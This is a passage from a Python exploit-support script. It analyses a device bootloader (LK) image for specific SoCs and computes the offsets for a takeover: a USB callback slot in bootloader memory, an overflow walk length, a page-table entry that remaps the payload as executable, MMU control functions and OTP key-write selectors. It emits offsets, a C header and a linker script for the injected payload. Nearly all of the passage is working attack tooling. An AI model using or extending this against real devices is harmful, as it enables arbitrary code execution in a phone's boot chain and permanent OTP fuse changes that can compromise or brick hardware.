        ("readback", V2_READBACK_ADDRESS, V2_READBACK_CAPACITY),
        ("lzma", V2_LZMA_ADDRESS, V2_LZMA_CAPACITY),
        ("pit", V2_PIT_ADDRESS, V2_PIT_CAPACITY),
    ]
    if not (0 < V2_SKIP_PRE_TOTAL < V2_SKIP_TARGET_ADDRESS <
            V2_CALLBACK_SLOT and V2_SKIP_LENGTH > 0 and V2_SKIP_PARTITION):
        raise RuntimeError("invalid skip layout")
    if V2_SKIP_PRE_TOTAL % 0x100000 or V2_SKIP_LENGTH > 0x7FFFFFFF:
        raise RuntimeError("unaligned skip layout")
    if V2_SKIP_BUFFER_END >= 0xE0000000 or \
            V2_SKIP2_BUFFER_END >= 0xE0000000:
        raise RuntimeError("skip copy crosses safe low-RAM end")
    for index, (name, base, size) in enumerate([bundle_region] + word_regions):
        if name == "bundle":
            if not (V2_STAGE_ADDRESS <= base < base + size <=
                    V2_STAGE_ADDRESS + V2_STAGE_TRANSFER_SIZE):
                raise RuntimeError("bundle outside static-NC staging window")
        elif not (V2_SKIP_TARGET_ADDRESS <= base < base + size <= LK_BASE):
            raise RuntimeError(f"{name} buffer outside safe post-skip window")
        for other, obase, osize in ([bundle_region] + word_regions)[:index]:
            if base < obase + osize and obase < base + size:
                raise RuntimeError(f"{name}/{other} buffers overlap")
    soc_id = int(layout.soc[3:])
    offsets = {
        "SOC": layout.soc, "SOC_ID": soc_id,
        "RESULT_OK": RESULT_OK, "BLOCK": 0x100000,
        "CODE_OFF": V2_CODE_OFFSET, "CODE_ADDR": code,
        "CODE_STORE_ADDR": code, "CODE_MAX": code_cap,
        "TAKEOVER_ENTRY": entry, "TRAMPOLINE_SIZE": 0,
        "CALLBACK_SLOT": V2_CALLBACK_SLOT,
        "STAGE_ADDRESS": V2_STAGE_ADDRESS,
        "STAGE_DECLARE_SIZE": V2_STAGE_DECLARE_SIZE,
        "STAGE_TRANSFER_SIZE": V2_STAGE_TRANSFER_SIZE,
        "STAGE_LOADER_OFFSET": V2_CODE_ADDRESS - V2_STAGE_ADDRESS,
        "STAGE_BUNDLE_OFFSET": V2_BUNDLE_ADDRESS - V2_STAGE_ADDRESS,
        "BUNDLE_ADDRESS": V2_BUNDLE_ADDRESS,
        "BUNDLE_CAPACITY": V2_BUNDLE_CAPACITY,
        "PACK_MAX": V2_BUNDLE_CAPACITY,
        "DECOMPRESS_ADDRESS": V2_DECOMPRESS_ADDRESS,
        "DECOMPRESS_CAPACITY": V2_DECOMPRESS_CAPACITY,
        "READBACK_ADDRESS": V2_READBACK_ADDRESS,
        "READBACK_CAPACITY": V2_READBACK_CAPACITY,
        "LZMA_WORKSPACE_ADDRESS": V2_LZMA_ADDRESS,
        "LZMA_WORKSPACE_CAPACITY": V2_LZMA_CAPACITY,
        "PIT_ADDRESS": V2_PIT_ADDRESS, "PIT_CAPACITY": V2_PIT_CAPACITY,
        "SKIP_PRE_TOTAL": V2_SKIP_PRE_TOTAL,
        "SKIP_TARGET_ADDRESS": V2_SKIP_TARGET_ADDRESS,
        "SKIP_TOTAL": V2_SKIP_TOTAL,
        "SKIP_LENGTH": V2_SKIP_LENGTH,
        "SKIP_STAGE_SIZE": V2_SKIP_STAGE_SIZE,
        "SKIP_PARTITION": V2_SKIP_PARTITION,
        "SKIP_BUFFER_BASE": V2_PARALLEL_BASE,
        "SKIP_BUFFER_END": V2_SKIP_BUFFER_END,
        "SKIP2_LENGTH": V2_SKIP2_LENGTH,
        "SKIP2_BUFFER_END": V2_SKIP2_BUFFER_END,
        "BLK_SHIFT": shift,
        "BLK_BREAD": bread, "BLK_BWRITE": bwrite,
        "SHA256": sha256, "SCREEN_CURSOR": cursor,
        "SCREEN_PRINTF": screen, "DISPLAY_UPDATE": update,
        "IN_BASE": in_base, "IN_SIZE": in_total, "IN_SLOT": in_slot,
        "PAR_BASE": par_base, "PAR_SIZE": par_total, "PAR_SLOT": par_slot,
        "OTP_SMC_ID": otp["smc_id"],
        "OTP_KEY2_WRITE": otp["write_selector"],
        "OTP_KEY2_USE": otp["use_selector"],
        "OTP_KEY2_CHECK": otp["check_selector"],
        "OTP_KEY2_USE_READ": otp["use_read_selector"],
        "OTP_KEY2_NOT_PROGRAMMED": otp["not_programmed"],
        "OTP_KEY2_INVALID_KEY": otp["invalid_key"],
        "OTP_KEY2_KEY_SIZE": otp["key_size"],
        "OTP_KEY2_STRUCT_SIZE": otp["struct_size"],
    }
    lines = []
    for key, value in offsets.items():
        lines.append(f"{key} = {value!r}\n" if isinstance(value, str)
                     else f"{key} = {value:#x}\n")
    (HERE / "offsets.py").write_text("".join(lines), encoding="utf-8")
    profile = (
        f"#define LOADER_SOC_ID {soc_id}U\n"
        f"#define LOADER_TAKEOVER_V2 1\n"
        f"#define RESULT_OK {RESULT_OK:#x}U\n"
        f"#define TAKEOVER_ENTRY {entry:#x}ULL\n"
        f"#define BLK_BREAD {bread:#x}ULL\n"
        f"#define BLK_BWRITE {bwrite:#x}ULL\n"
        f"#define BLK_SHIFT {shift}U\n"
        f"#define SHA256 {sha256:#x}ULL\n"
        f"#define SCREEN_CURSOR {cursor:#x}ULL\n"
        f"#define SCREEN_PRINTF {screen:#x}ULL\n"
        f"#define DISPLAY_UPDATE {update:#x}ULL\n"
        f"#define DECOMPRESS_ADDRESS {V2_DECOMPRESS_ADDRESS:#x}ULL\n"
        f"#define DECOMPRESS_CAPACITY {V2_DECOMPRESS_CAPACITY:#x}U\n"
        f"#define READBACK_ADDRESS {V2_READBACK_ADDRESS:#x}ULL\n"
        f"#define READBACK_CAPACITY {V2_READBACK_CAPACITY:#x}U\n"
        f"#define PIT_ADDRESS {V2_PIT_ADDRESS:#x}ULL\n"
        f"#define PIT_CAPACITY {V2_PIT_CAPACITY:#x}U\n"
        f"#define LZMA_WORKSPACE_ADDRESS {V2_LZMA_ADDRESS:#x}ULL\n"
        f"#define LZMA_WORKSPACE_CAPACITY {V2_LZMA_CAPACITY:#x}U\n"
        f"#define CODE_ADDRESS {code:#x}ULL\n"
        f"#define CODE_CAPACITY {code_cap:#x}U\n"
        f"#define BUNDLE_ADDRESS {V2_BUNDLE_ADDRESS:#x}ULL\n"
        f"#define BUNDLE_CAPACITY {V2_BUNDLE_CAPACITY:#x}U\n"
        f"#define PAYLOAD_CAPACITY {code_cap:#x}U\n"
        f"#define OTP_SMC_ID {otp['smc_id']:#x}U\n"
        f"#define OTP_KEY2_WRITE {otp['write_selector']:#x}U\n"
        f"#define OTP_KEY2_USE {otp['use_selector']:#x}U\n"
        f"#define OTP_KEY2_CHECK {otp['check_selector']:#x}U\n"
        f"#define OTP_KEY2_USE_READ {otp['use_read_selector']:#x}U\n"
        f"#define OTP_KEY2_NOT_PROGRAMMED {otp['not_programmed']:#x}U\n"
        f"#define OTP_KEY2_INVALID_KEY {otp['invalid_key']:#x}U\n"
        f"#define OTP_KEY2_STRUCT_SIZE {otp['struct_size']:#x}U\n"
    )
    (HERE / "loader_profile.h").write_text(profile, encoding="utf-8")
    (HERE / "link.ld").write_text(
        "ENTRY(_start)\n"
        "SECTIONS\n"
        "{\n"
        f"    . = {code:#x};\n"
        "    __code_start = .;\n"
        "    .code : { KEEP(*(.text.entry)) KEEP(*(.text.keep)) *(.text*) *(.rodata*) *(.data*) }\n"
        "    __code_end = .;\n"
        f"    ASSERT(__code_end - __code_start <= {code_cap:#x}, \"code exceeds {code_cap} bytes\")\n"
        "    .bss (NOLOAD) : { *(.bss*) *(COMMON) }\n"
        "    ASSERT(SIZEOF(.bss) == 0, \"payload must not use BSS\")\n"
        "    /DISCARD/ : { *(.comment*) *(.note*) *(.eh_frame*) }\n"
        "}\n",
        encoding="utf-8",
    )
    print(
        f"{layout.soc}: {path} {hashlib.sha256(data).hexdigest()} "
        f"base={LK_BASE:#x} entry={entry:#x} code={code:#x}"
        f"+{code_cap:#x} bundle={V2_BUNDLE_ADDRESS:#x} "
        f"skip={V2_SKIP_PRE_TOTAL:#x}+{V2_SKIP_LENGTH:#x}->{V2_SKIP_TARGET_ADDRESS:#x} "
        f"blk_shift={shift} otp={otp['write_selector']:#x}/{otp['use_selector']:#x} "
        f"otp_read={otp['check_selector']:#x}/{otp['use_read_selector']:#x}"
    )


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("image", type=Path)
    ap.add_argument("--soc", required=True, choices=SOCS)
    ap.add_argument("--raw-lk", action="store_true")
    ap.add_argument("--diagnose", action="store_true",
                    help="run every heuristic and report all results")
    a = ap.parse_args()
    path = a.image.resolve()
    data, layout = load_lk(path, a.soc, a.raw_lk)

    global LK_BASE
    if a.diagnose:
        diagnose(data, layout)
        return
    if layout.soc == "s5e9945":
        resolve_v2(data, layout, path)
        return
    LK_BASE, _, bss_lo, bss_hi = image_map(data)
    in_base, in_total, in_slot = input_map(data)
    par_base, par_total, par_slot = parallel(data)
    out_base, block = comp_output(data)
    reply, callback, send = send_info(data, bss_lo, bss_hi)

    maps = []
    for off in range(0, len(data) - 0x28, 8):
        ent = struct.unpack_from("<5Q", data, off)
        if ent[1] == in_base and ent[2] >= in_base + in_total and ent[3] == in_base:
            maps.append(ent)
    if len(maps) != 1:
        raise RuntimeError(f"input mapping: {maps}")
    if (layout.code_area == "download" and
            maps[0][4] & ((1 << 53) | (1 << 54))):
        raise RuntimeError("payload staging area is not executable")

    slots = in_total // in_slot
    if slots < 2 or in_total != slots * in_slot:
        raise RuntimeError("unexpected V3 slot count")
    par_slots = par_total // par_slot
    if par_slots < 2 or par_total < par_slots * par_slot:
        raise RuntimeError("unexpected parallel V3 slot count")
    if slots < 4:
        raise RuntimeError("loader needs four V3 input slots")
    if slots != par_slots:
        raise RuntimeError("input and parallel slot counts differ")
    code_slot = slots - 1
    pack_slot = code_slot - 1
    code_base = in_base + code_slot * in_slot
    code_store = code_base + CODE_OFFSET
    if layout.code_area == "download":
        code = code_store
        pte = pte_value = 0
        stage_store = stage = 0
        restore = mmu_off = mmu_on = 0
    else:
        block_size = 0x200000
        alias = layout.alias_base
        physical = code_store & -block_size
        code = alias + code_store - physical
        pte = l2_table(data) + (alias >> 21) * 8
        flags = (maps[0][4] | PTE_PRIV_RO) & ~((1 << 53) | (1 << 54))
        pte_value = physical | flags
        pte_off = pte - LK_BASE
        if (alias % block_size or alias + block_size > 1 << 36 or
                pte_value & 3 != 1 or not 0 <= pte_off <= len(data) - 8 or
                any(data[pte_off:pte_off + 8])):
            raise RuntimeError("invalid loader alias")
        stage_store = code_base + STAGE_OFFSET
        stage = alias + stage_store - physical
        restore, mmu_off, mmu_on = control_fns(data)
    code_off = CODE_OFFSET
    code_cap = CODE_CAPACITY
    reserve = block
    pack_base = in_base + pack_slot * in_slot
    pack = pack_base + reserve
    context = pack_base if pte else 0
    stack = pack_base + STACK_OFFSET if pte else 0
    write = reply
    cb_off = callback - write
    ctl_len = cb_off + 8
    walk = write - out_base
    if not 0 < walk < 1 << 32:
        raise RuntimeError("USB callback is outside the accumulator walk")
    if not bss_lo < callback < bss_hi:
        raise RuntimeError("USB callback is outside LK BSS")
    code_end = in_base + (code_slot + 1) * in_slot
    reply_buf = code_end - PAGE_SIZE
    work = pack_base + in_slot - 4 * PAGE_SIZE
    pit = work - 4 * PAGE_SIZE
    pack_cap = min(pit - pack, par_slot - reserve)
    if (reply_buf + 8 > code_end or pack_cap <= 0 or
            code_store + code_cap > code_base + PAGE_SIZE or
            pte and (stage_store + 0xB0 != code_store or
                     context + CONTEXT_SIZE > stack or
                     stack >= pack) or
            reserve >= par_slot or pit <= pack):
        raise RuntimeError("invalid loader memory layout")
    bread, read_slot = named_fn(data, b"blk_bread")
    bwrite, write_slot = named_fn(data, b"blk_bwrite")
    if write_slot != read_slot + 8:
        raise RuntimeError("block I/O vtable")
    shift = io_shift(data, bread)
    sha256 = sha256_fn(data)
    cursor, screen, update = screen_fns(data)
    soc_id = int(layout.soc[3:])

    (HERE / "offsets.py").write_text(
        f"SOC = {layout.soc!r}\n"
        f"SOC_ID = {soc_id}\n"
        f"RESULT_OK = {RESULT_OK:#x}\n"
        f"BLOCK = {block:#x}\n"
        f"CB_OFF = {cb_off:#x}\n"
        f"OUT_BASE = {out_base:#x}\n"
        f"CTL_LEN = {ctl_len:#x}\n"
        f"WALK_LEN = {walk:#x}\n"
        f"CODE_OFF = {code_off:#x}\n"
        f"CODE_ADDR = {code:#x}\n"
        f"CODE_STORE_ADDR = {code_store:#x}\n"
        f"CODE_MAX = {code_cap:#x}\n"
        f"PTE_ADDR = {pte:#x}\n"
        f"PTE_VALUE = {pte_value:#x}\n"
        f"STAGE_STORE_ADDR = {stage_store:#x}\n"
        f"STAGE_ADDR = {stage:#x}\n"
        f"CONTEXT_ADDR = {context:#x}\n"
        f"STACK_ADDR = {stack:#x}\n"
        f"CONTEXT_RESTORE = {restore:#x}\n"
        f"MMU_DISABLE = {mmu_off:#x}\n"
        f"MMU_ENABLE = {mmu_on:#x}\n"
        f"PACK_SLOT = {pack_slot}\n"
        f"RESERVE = {reserve:#x}\n"
        f"PACK_ADDR = {pack:#x}\n"
        f"PACK_MAX = {pack_cap:#x}\n"
        f"IN_BASE = {in_base:#x}\n"
        f"IN_SIZE = {in_total:#x}\n"
        f"IN_SLOT = {in_slot:#x}\n"
        f"RAW_ADDR = {in_base:#x}\n"
        f"READ_ADDR = {in_base + in_slot:#x}\n"
        f"PIT_ADDR = {pit:#x}\n"
        f"PIT_MAX = {4 * PAGE_SIZE:#x}\n"
        f"LZMA_ADDR = {work:#x}\n"
        f"LZMA_MAX = {4 * PAGE_SIZE:#x}\n"
        f"REPLY_ADDR = {reply_buf:#x}\n"
        f"CODE_SLOT = {code_slot}\n"
        f"PAR_BASE = {par_base:#x}\n"
        f"PAR_SIZE = {par_total:#x}\n"
        f"PAR_SLOT = {par_slot:#x}\n"
        f"WRITE_ADDR = {write:#x}\n"
        f"BLK_SHIFT = {shift}\n",
        encoding="utf-8",
    )
    loader_profile = (
        f"#define LOADER_SOC_ID {soc_id}U\n"
        f"#define RESULT_OK {RESULT_OK:#x}U\n"
        f"#define SEND_CALLBACK {callback:#x}ULL\n"
        f"#define SEND_CALLBACK_DEFAULT {send:#x}ULL\n"
        f"#define BLK_BREAD {bread:#x}ULL\n"
        f"#define BLK_BWRITE {bwrite:#x}ULL\n"
        f"#define BLK_SHIFT {shift}U\n"
        f"#define SHA256 {sha256:#x}ULL\n"
        f"#define SCREEN_CURSOR {cursor:#x}ULL\n"
        f"#define SCREEN_PRINTF {screen:#x}ULL\n"
        f"#define DISPLAY_UPDATE {update:#x}ULL\n"
        f"#define DECOMPRESS_ADDRESS {in_base:#x}ULL\n"
        f"#define DECOMPRESS_CAPACITY {in_slot:#x}U\n"
        f"#define READBACK_ADDRESS {in_base + in_slot:#x}ULL\n"
        f"#define READBACK_CAPACITY {in_slot:#x}U\n"
        f"#define PIT_ADDRESS {pit:#x}ULL\n"
        f"#define PIT_CAPACITY {4 * PAGE_SIZE:#x}U\n"
        f"#define LZMA_WORKSPACE_ADDRESS {work:#x}ULL\n"
        f"#define LZMA_WORKSPACE_CAPACITY {PAGE_SIZE * 4:#x}U\n"
        f"#define CODE_ADDRESS {code:#x}ULL\n"
        f"#define CODE_CAPACITY {code_cap:#x}U\n"
        f"#define BUNDLE_ADDRESS {pack:#x}ULL\n"
        f"#define BUNDLE_CAPACITY {pack_cap:#x}U\n"
        f"#define PAYLOAD_CAPACITY {code_cap:#x}U\n"
    )
    (HERE / "loader_profile.h").write_text(
        loader_profile,
        encoding="utf-8",
    )
    (HERE / "link.ld").write_text(
        "ENTRY(_start)\n"
        "SECTIONS\n"
        "{\n"
        f"    . = {code:#x};\n"
        "    __code_start = .;\n"
        "    .code : { KEEP(*(.text.entry)) KEEP(*(.text.keep)) *(.text*) *(.rodata*) *(.data*) }\n"
        "    __code_end = .;\n"
        f"    ASSERT(__code_end - __code_start <= {code_cap:#x}, \"code exceeds {code_cap} bytes\")\n"
        "    .bss (NOLOAD) : { *(.bss*) *(COMMON) }\n"
        "    ASSERT(SIZEOF(.bss) == 0, \"payload must not use BSS\")\n"
        "    /DISCARD/ : { *(.comment*) *(.note*) *(.eh_frame*) }\n"
        "}\n",
        encoding="utf-8",
    )
    print(
        f"{layout.soc}: {path} {hashlib.sha256(data).hexdigest()} base={LK_BASE:#x} "
        f"in={in_base:#x} pack={pack:#x} code={code:#x} out={out_base:#x} "
        f"write={write:#x} cb={callback:#x} walk={walk:#x}"
    )


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        raise SystemExit(f"error: {exc}")
